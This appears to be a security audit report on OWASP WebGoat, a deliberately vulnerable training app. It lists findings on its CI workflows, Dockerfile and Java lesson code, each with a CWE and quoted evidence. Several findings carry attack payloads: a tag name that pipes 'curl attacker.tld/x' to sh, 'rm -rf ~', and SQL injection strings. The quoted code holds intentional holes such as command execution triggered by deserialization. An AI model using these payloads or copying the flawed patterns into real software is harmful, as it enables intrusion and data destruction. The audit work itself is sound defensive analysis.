
## .github/workflows/build.yml

### [MEDIUM] Third-party and first-party actions pinned to mutable tags instead of full commit SHAs
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-829
- **Evidence**:
```
uses: actions/checkout@v7
uses: actions/setup-python@v7
uses: pre-commit/action@v3.0.1
uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All external actions are referenced by mutable version tags (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than immutable commit SHAs. Tags are freely re-pointed: if any of these actions (or accounts/repositories controlling the tag) is compromised or the tag is re-used, the workflow will execute attacker-controlled code in the CI environment — with access to the workflow's runner, cached Maven dependencies, and whatever `GITHUB_TOKEN` permissions are in effect. Pinning to full-length commit SHAs (with the version as a comment) closes this vector.

### [LOW] Missing explicit `permissions` block for GITHUB_TOKEN
- **File**: `.github/workflows/build.yml:2`
- **CWE**: CWE-732
- **Evidence**:
```
name: "Main / Pull requests build"
on:
    pull_request:
```
- **Explanation**: The workflow declares no `permissions:` key, so `GITHUB_TOKEN` inherits the repository/organization default for that event. If the default is permissive (write-all), any code executed in this job — including build scripts, Maven plugins, or pre-commit hooks from an untrusted PR — can use the token for write operations (contents, releases, issues, packages, OIDC, etc.). Setting `permissions: contents: read` (or the narrowest set needed) removes this class of exposure. Note fork PRs run with a read-only token in the execution context, but same-repository PRs and `push` to `main` are not protected by that, and the job still touches the checkout/caches.

No vulnerabilities found beyond the two items above.

## .github/workflows/release.yml

### [HIGH] Script injection via attacker-controlled tag name (unquoted `${{ ... }}` in `run` blocks)
- **File**: `.github/workflows/release.yml:23` (also line 30)
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow is triggered by tag pushes matching `v*`, and `github.ref_name` (the tag name) is interpolated directly into shell scripts without quoting or sanitization. Tag names are not restricted to `[A-Za-z0-9._-]`; characters like `$( )`, `;`, and backticks are valid in git refnames. A tag such as `v$(curl attacker.tld/x|sh)` passes the `v*` filter. The first `echo` then embeds `$( )` into the `run` script — the shell executes the command substitution immediately (both in the `echo` line and in the `WEBGOAT_MAVEN_VERSION=${{ ... }}` assignment), and the value persisted to `$GITHUB_ENV` can also be used to inject arbitrary env-var content. The later `mvn ... -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}` step interpolates the attacker-controlled env value back into the script text, so `;`/spaces-adjacent metacharacters (`v;rm -rf ~`) yield further arbitrary command execution inside the release runner with the job's `contents: write` permission. Because tags are not governed by main-branch protection rules, a write-access collaborator who is otherwise unable to merge to `main` can exploit this to execute code in the release pipeline (and shape the Docker images/release assets) before any protections around the main branch apply.

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags instead of immutable commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
        - uses: softprops/action-gh-release@v3
...
        - uses: docker/setup-qemu-action@v4.2.0
        - uses: docker/setup-buildx-action@v4
        - uses: docker/login-action@v4.7.0
        - uses: docker/build-push-action@v7.3.0
...
        - uses: devops-infra/action-commit-push@v1.5.0
        - uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: These actions (which handle `GITHUB_TOKEN`, `DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN`, Docker Hub push, and draft-release creation) are referenced by mutable version tags rather than full commit SHAs. A tag can be repointed or the maintainer's account compromised, causing the release pipeline to run attacker-controlled code with release-time secrets (Docker Hub credentials, token with `contents: write` and `pull-requests: write`) and to publish signed-looking artifacts (Docker images, release notes) that are actually attacker-built. Official actions like `actions/checkout@v7` should also be SHA-pinned for the same reason. Pinning to a full commit SHA and adding review/approval for action updates would mitigate this.

## Dockerfile

### [LOW] Base image referenced by mutable tag without digest pinning
- **File**: `Dockerfile:2`
- **CWE**: CWE-829
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The image is pulled by a floating tag (`25-jdk-noble`) rather than being pinned to a digest (e.g., `eclipse-temurin:25-jdk-noble@sha256:...`). The tag is re-pointed by the publisher over time and can be swapped for a different or compromised image without the source changing, silently altering the exact JVM/base OS the application runs on — a supply-chain integrity weakness. Pinning the digest and/or verifying image provenance (e.g., via a signature/attestation) would make the build reproducible and checkable.

Everything else in the file is not a real defect: the container does run as a non-root user (`USER webgoat`), the entrypoint is in exec form (no shell injection, proper signal handling), the `.jar` is `COPY --chown`'d to the app user, and `EXPOSE` only documents/publishes nothing by itself. The app's deliberately-insecure behavior is inherent to WebGoat's purpose and is not a flaw of this Dockerfile. Note also that the `HEALTHCHECK` uses `curl` over plain `http://localhost` — harmless for a localhost liveness check, and worth confirming the base image actually ships `curl`.

_Only one weakness found._

## pom.xml

### [LOW] Unpinned third-party Maven plugin version in `owasp` profile
- **File**: `pom.xml:841`
- **CWE**: CWE-829
- **Evidence**:
```
            <plugin>
              <groupId>org.owasp</groupId>
              <artifactId>dependency-check-maven</artifactId>
              <configuration>
```
- **Explanation**: The `owasp` profile invokes `org.owasp:dependency-check-maven` with no `<version>` element. This plugin is not managed by `spring-boot-starter-parent`'s pluginManagement, so at build time Maven silently resolves the latest release from the remote repository. A new, potentially compromised (or merely different, non-reproducible) build plugin can be pulled in without any pinned verification, breaking build integrity and supply-chain guarantees for the artifact. Pinning the exact version (and ideally an explicit hash/expected checksum) in the `<plugin>` block removes the risk.

_No other exploitable vulnerabilities found in this file._ The intentionally vulnerable dependencies (e.g., xstream, commons-collections, jjwt, checkstyle, zxcvbn) are pinned deliberately for WebGoat's training lessons ("do not update necessary for lesson") and are not findings here.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Unsafe deserialization triggering OS command execution during `readObject`
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502 (Insecure Deserialization), with CWE-78 (OS Command Injection) sink
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
      // unserialize data so taskName and taskAction are available
      stream.defaultReadObject();

      // do something with the data
      log.info("restoring task: {}", taskName);
      log.info("restoring time: {}", requestedExecutionTime);

      if (requestedExecutionTime != null
          && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
              || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
        // do nothing is the time is not within 10 minutes after the object has been created
        log.debug(this.toString());
        throw new IllegalArgumentException("outdated");
      }

      // condition is here to prevent you from destroying the goat altogether
      if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
          && taskAction.length() < 22) {
        log.info("about to execute: {}", taskAction);
        try {
          Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The `readObject` method is invoked automatically whenever a `VulnerableTaskHolder` is deserialized, and it executes `taskAction` as an OS command via `Runtime.exec` — a field whose value is fully determined by the attacker in the serialized byte stream. The `requestedExecutionTime` freshness gate (rejects only timestamps older than 10 minutes or in the future) is bypassable by simply serializing an object whose `requestedExecutionTime` is set to a recent past time. The only remaining control is a prefix check (`startsWith("sleep")` / `startsWith("ping")`) with a 22-character length cap, which is not a meaningful authorization: an attacker-controlled `ping` invocation can reach internal addresses or arbitrary ping targets, and `Runtime.exec` runs the attacker-controlled string as a command. Any consumer that unmarshals client-supplied bytes into this class (e.g., a Java `ObjectInputStream`, RMI, or a deserialization endpoint) therefore executes attacker-chosen OS commands from within deserialization. This is a deserialization-triggered command-execution sink; deserialization must never result in side effects, and any execution here is unauthorized and unauthenticated. Note the `taskAction.length() < 22` / `startsWith(...)` filter does not make the scheme safe — it is a bypassable string heuristic, not an allowlist of commands with validated arguments.

_No other independent, concretely exploitable weaknesses were identified in this file (e.g., no shells/injection beyond the above, no hardcoded secrets, no crypto misuse)._

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Spring Security's CSRF protection is explicitly disabled, leaving all state-changing endpoints (including lesson forms, mail posting, admin functions) unprotected against cross-site request forgery. An attacker can craft a malicious page that submits authenticated user requests to the application, performing unintended actions with the victim's session.

### [HIGH] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-16 (Configuration / missing security headers)
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes standard protections such as X-Content-Type-Options, X-Frame-Options, Content-Security-Policy, and Referrer-Policy. The application is left exposed to clickjacking, MIME-sniffing attacks, and other header-related weaknesses.

### [HIGH] Plaintext password storage/comparison (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256 / CWE-916 (Storing passwords in cleartext; weak hashing)
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The password encoder is `NoOpPasswordEncoder`, which stores and compares passwords in cleartext. Any stored or intercepted credentials are trivially recoverable, and authentication provides no protection against credential disclosure or reuse.

### [MEDIUM] POST /mail endpoint permitted without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: POST requests to `/mail` are allowed without authentication. An unauthenticated attacker can submit arbitrary mail messages to the mailbox (spam/forged mail), which the comment says is needed for lesson delivery — the consequence is an open unauthenticated mail-ingestion endpoint, with no validation or rate limiting enforced by the security layer.

### [MEDIUM] /actuator/** permitted without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
"/registration",
"/register.mvc",
"/actuator/**")
.permitAll()
```
- **Explanation**: All Spring Actuator endpoints are reachable without authentication. Depending on which actuator endpoints are exposed (health, info, env, mappings, metrics, etc.), this can leak application internals, configuration, environment variables, or other sensitive data to unauthenticated users.

Note: this application is OWASP WebGoat, a deliberately vulnerable training tool, so several of the above are intentional teaching constructs; they are still reported here as concrete, exploitable weaknesses in the code as written.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Unauthenticated endpoint deletes the entire mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862 (Missing Authorization) / CWE-284
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: `DELETE /mail` performs `mailboxRepository.deleteAll()` — a wipe of every email row across all users — with no `Authentication` parameter, no role check, and no ownership validation. Any unauthenticated (or any authenticated) caller can invoke it and destroy every user's mailbox, including mail addressed to other users. This is a denial of service with data loss and a broken access-control flaw.

### [HIGH] Unauthenticated, unvalidated email submission allows writing to arbitrary recipients
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-306 / CWE-639 (Improper Authorization) / CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: `POST /mail` binds an `Email` directly from the request body and persists it with no authentication check and no validation of the recipient (or any other field). An attacker can submit an email with any `recipient` value — e.g., forging mail into another user's inbox, or flooding the mailbox — without being the authenticated sender. The server only stamps `time`; it does not verify who is sending or whether the recipient is legitimate, so arbitrary mail records are created.

### [MEDIUM] Missing authorization on read endpoints defaults unauthenticated users to the "anonymous" mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:34`
- **CWE**: CWE-306 (Missing Authentication for Critical Function) / CWE-639
- **Evidence**:
```java
  @GetMapping("/mail")
  public ModelAndView mail(Authentication authentication, Model model) {
    String username = (null != authentication) ? authentication.getName() : "anonymous";
    ...
    List<Email> emails = mailboxRepository.findByRecipientOrderByTimeDesc(username);
```
- **Explanation**: When there is no authenticated principal, the controller silently falls back to the literal recipient name `"anonymous"` and serves/marks-as-read whatever mail is stored for that bucket via `GET /mail` and `/mail/count`. Because the mailbox is supposed to be per-user, handling the missing-principal case as a real, queryable mailbox means unauthenticated callers can view and (by opening `/mail`, which sets every email read) mutate the "anonymous" mailbox. At minimum this should deny anonymous access rather than treating it as a valid recipient.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL injection via unsanitized username in CREATE SCHEMA statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
private void createLessonsForUser(WebGoatUser webGoatUser) {
  jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
  flywayLessons.apply(webGoatUser.getUsername()).migrate();
}
```
- **Explanation**: The `username` is concatenated directly into a raw SQL string. The username originates from `addUser(String username, String password)` (registration) and is never validated or escaped. An attacker-controlled username containing a double quote (e.g. `x" authorization dba; ... --`) breaks out of the quoted identifier and injects arbitrary SQL executed with `authorization dba`. Combined with a driver that allows multi-statement execution (e.g. H2), this can be used to create/drop schemas, modify or drop tables, and otherwise bypass the intended tenant isolation between users — turning user self-registration into arbitrary database access. Parameterized/identifier-escaped handling (e.g. properly quoting/validating the identifier) is required.

### [HIGH] Existing user's password is overwritten with no guard
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:47`
- **CWE**: CWE-284
- **Evidence**:
```java
var userAlreadyExists = userRepository.existsByUsername(username);
var webGoatUser = userRepository.save(new WebGoatUser(username, password));

if (!userAlreadyExists) {
  userTrackerRepository.save(...);
  createLessonsForUser(webGoatUser);
  sendWelcomeEmail(username);
}
```
- **Explanation**: `save()` is called unconditionally, before the existence check is consulted. The `userAlreadyExists` flag is only used to skip creating the tracker/lessons/welcome email; it does not prevent the save. Since the entity is constructed from the supplied username/password, re-registering an existing account overwrites that account's stored credentials with the caller-supplied plain-text password (WebGoat intentionally stores passwords unencoded). Any unauthenticated registration path therefore allows an attacker to take over an existing account's password — the existence check should instead abort the operation (or at least refuse to overwrite an existing user's credentials) before saving.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Account verification bypass — missing keys pass the check

- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63`
- **CWE**: CWE-287
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The safeguard only rejects a submission when the expected key is present *and* wrong. The size gate (`size() != 2`) does not validate which keys were submitted, so a caller can submit a map with the correct entry count but entirely different keys — e.g. `{"foo": "a", "bar": "b"}` or `{"secQuestion0": "Dr. Watson", "unrelated": "x"}` — and every check passes, returning `true` without any required answer ever being validated. An attacker can therefore bypass the account-verification flow (e.g., to proceed as an already-authorized user) by sending arbitrary key/value pairs that happen to total the expected size. The fix is to require exact key presence and correct values for every required question (e.g., check that the two expected keys are present and match), not to reject only on mismatch.

### [MEDIUM] `userId` parameter is ignored — verification always applies to the hardcoded user

- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-863
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
```
- **Explanation**: The method accepts an `Integer userId` but never references it — both the size gate and both answer checks read from `secQuestionStore.get(verifyUserId)`, the fixed constant `1223445`. Any caller can pass any `userId` and the outcome will always be derived from that one hardcoded user's stored questions, so an attacker is not actually verified against their own identity/attributes. This turns the verification result into a single-tenant verdict regardless of the claimed user. The store/lookup should be keyed off the supplied `userId`, and lookup failures should fail closed.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL injection via string concatenation in password query

- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The query is built by concatenating user-controlled values into the SQL string and then passed to `prepareStatement(...)`. Because no `?` placeholders are used, the prepared-statement binding does nothing to prevent injection — the attacker's `password_login` is interpolated directly into the SQL. An unauthenticated user submitting a payload such as `' or '1'='1` (or a crafted string to extract the flag/other rows) can bypass the password check and satisfy the `resultSet.next()` success condition. Note that this is a deliberately vulnerable training challenge (WebGoat) intended to demonstrate injection, so it is not a defect in a production system; the `username_login` value is also gated by the `"Larry"` equality check, so the injection surface is effectively the `password_login` parameter.

_Note: This endpoint intentionally ships a vulnerable query to teach the lesson; do not copy this pattern into untrusted production code._

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

A note on context first: this file is part of WebGoat, an intentionally vulnerable training application, so some weakness here is by design. That said, the genuine code‑level cryptographic weakness present in the file is as follows.

### [HIGH] RSA public exponent chosen from small Fermat primes (3, 5, 17, 257) instead of 65537

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-45`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };
  ...
      new RSAKeyGenParameterSpec(
          2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The newly generated 2048-bit RSA key pair uses a randomly selected public exponent drawn uniformly from {3, 5, 17, 257, 65537}. Any key generated with e = 3/5/17/257 has a small public exponent, which is a known, exploitable cryptographic weakness: ciphertexts can be recovered via low-exponent attacks (e.g., extracting the e-th root of the ciphertext when the plaintext is smaller than n^(1/e), or Håstad-style broadcast/common-modulus attacks across related keys). The standard safe exponent (65537) is only one of five equally likely choices, so ~80% of generated keys are weak. If this helper is reused outside the training sandbox — e.g., a real service signing or encrypting with these keys — plaintext confidentiality/integrity is not guaranteed.

No other concrete weaknesses (hardcoded secrets, injection, insecure deserialization, broken access control) are present in this file. `verifyAssignment`/`verifyMessage` fail closed on error, and the hex-string modulus comparison is brittle but does not bypass the signature check.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

Note: this is WebGoat, a deliberately insecure training application, so several of these weaknesses are the intended teaching points rather than unintended defects. They are reported as code-level weaknesses as requested.

### [HIGH] Hardcoded weak secrets used as the credential set
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The candidate secrets are a hardcoded list of five trivially guessable passwords. Anyone with source access (or who can observe the training app's behavior) can enumerate the entire credential space; the "secret" has at most ~log2(5) ≈ 2.3 bits of entropy. This makes the exercise's hash trivially crackable and, outside a training context, would be a critical credential-storage failure.

### [HIGH] Unsalted, broken MD5 used to hash secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-328
- **Evidence**:
```
    String secret = SECRETS[new Random().nextInt(SECRETS.length)];

    MessageDigest md = MessageDigest.getInstance("MD5");
    md.update(secret.getBytes());
    byte[] digest = md.digest();
```
- **Explanation**: MD5 is cryptographically broken (collision attacks) and here the hash is unsalted and un-iterated, so the returned hash is directly checkable against a precomputed rainbow table of the five candidates. An attacker who obtains the returned MD5 string can recover the secret in milliseconds without guessing interactively. The same pattern is used for the SHA-256 variant (line 83-88) with no salt or KDF.

### [MEDIUM] Cryptographically weak randomness for secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
    String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a non-cryptographic pseudo-random generator. Combined with a five-element selection space it is not security-relevant on its own, but it signals reliance on predictable output; a proper `SecureRandom` would be required if this logic were ever reused outside the lesson.

### [LOW] Non-constant-time comparison of answers
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:74`
- **CWE**: CWE-208
- **Evidence**:
```
    if (answer_pwd1.equals(md5Secret) && answer_pwd2.equals(sha256Secret)) {
```
- **Explanation**: `String.equals` short-circuits on the first mismatched character, leaking timing information about the stored secret. Impact is negligible here because the secret space is only five fixed values, but a constant-time comparison would be the correct pattern for credential checking.

(Non-security observation, not reported as a finding: line 53 reads attribute `sha256` but lines 57-58 store `sha256Hash`, so the displayed hash value is regenerated on each call and can disagree with the session's stored `sha256Secret`.)

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key exposed to any caller via unauthenticated GET endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:39`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
}
```
- **Explanation**: Any unauthenticated client that reaches `/crypto/signing/getprivate` receives a freshly generated (or existing session-stored) RSA private key in PEM format, with no authorization check, no authentication requirement, and no session/CSRF validation. Because the endpoint is a plain GET, the key can be exfiltrated via links, browsers, or automated tools. Any holder of this private key can sign messages that verify against the session's public key, defeating the purpose of public-key signing. (Note: this endpoint is the intended mechanism of the WebGoat signing lesson; treated as-is, it is a real private-key disclosure.)

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Deserialization of untrusted user input via `ObjectInputStream`
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:43`
- **CWE**: CWE-502
- **Evidence**:
```java
b64token = token.replace('-', '+').replace('_', '/');

try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is decoded from Base64 and passed directly to `ObjectInputStream.readObject()` with no allow-listing of expected classes and no filter (e.g., no `ObjectInputFilter`). An attacker can supply a serialized payload for which deserialization triggers code execution through a vulnerable library gadget chain on the classpath; the subsequent `instanceof VulnerableTaskHolder` check happens only after deserialization runs, so any side effects (e.g., command execution) already occur before the check. This yields arbitrary code execution / full RCE on the server. (Note: this matches the lesson's intended behavior in WebGoat, a deliberately vulnerable training application — it must not be present in a production deployment.)

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

Note up front: this file is from OWASP WebGoat, an intentionally vulnerable teaching application — the weaknesses below are the intended lesson content, not accidental defects in a production system. Still, they are real, verifiable weaknesses in the shown code.

### [HIGH] Predictable session ID generation enabling session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:30`
- **CWE**: CWE-330
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are derived from a static, monotonically increasing counter plus the current epoch millisecond. The initial seed uses `new Random().nextLong()` rather than a CSPRNG, and its magnitude is irrelevant because the ID is a sequential counter (`++id`) with a millisecond timestamp. An attacker who can observe or guess the seed/state can enumerate valid session IDs (e.g., by observing one issued ID and incrementing it), then submit the guessed ID to authenticate as that session (`sessions.contains(authentication.getId())` at line 41 is the only check). Combined with the `authorizedUserAutoLogin()` path (line 55) which silently adds live sessions to the shared queue, an attacker can obtain a valid authenticated session ID — demonstrating session hijacking / fixation. Impact: full account compromise for any weakly-protected user whose session ID is guessable; this is precisely the insecure mechanism the lesson demonstrates.

### [MEDIUM] Random session creation without authenticated proof of identity (auto-login leak)
- **File**: `.../HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-345
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: An authenticated session is created and added to the shared session queue with no verified user identity (75% of calls), with the session ID derived from the predictable counter/timestamp above. Any party able to guess or observe the generated ID can present it as their own. Also note `sessions` is an unsynchronized `LinkedList` mutated from a shared singleton (`@ApplicationScope`), so concurrent requests can corrupt the queue; combined with the predictable IDs and the `contains`-based check, this widens the hijacking surface.

If this were a real application, the fix would be: generate session IDs with a CSPRNG (e.g., `SecureRandom` / UUID.randomUUID), never derive them from counters/timestamps, use a cryptographically secure session store with proper invalidation on logout/timeout, avoid auto-login without user authentication, and synchronize the session store.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) via unauthorized profile update
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
  // everyone, right?
  // Except that this is a vulnerable app ... so we will
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an arbitrary `userId` path variable and updates that profile's `color` and `role` with attacker-controlled values from the request body, without verifying that `userId` matches the authenticated user (or that the caller is permitted to edit that profile). Any authenticated session can overwrite another user's profile (e.g., set `role` to 1 and `color` to "red" to reach the "success" branch) simply by issuing a `PUT` to `/IDOR/profile/<victim-user-id>`. Note the submitted `userId` is taken from the client (`userSubmittedProfile.getUserId()`), not from the session/authentication context, and only the non-equality check against `authUserId` is used — there is no server-side ownership or role check. Impact: unauthorized modification of other users' profiles / privilege-relevant attributes. (Note: this is the intentionally vulnerable lesson in the WebGoat training application — the code even documents that it is deliberately insecure — but it is a real, exploitable authorization flaw as written.)

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

Note: this file is part of WebGoat, a deliberately vulnerable training application whose lesson code intentionally omits access controls. I'm reporting it factually as the code presents; it is not a defect in a production deployment. Be aware that WebGoat must never be exposed to untrusted networks.

### [HIGH] IDOR / horizontal access control bypass in profile lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:39`
- **CWE**: CWE-639
- **Evidence**:
```java
@GetMapping(
    path = "/IDOR/profile/{userId}",
    produces = {"application/json"})
@ResponseBody
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
```
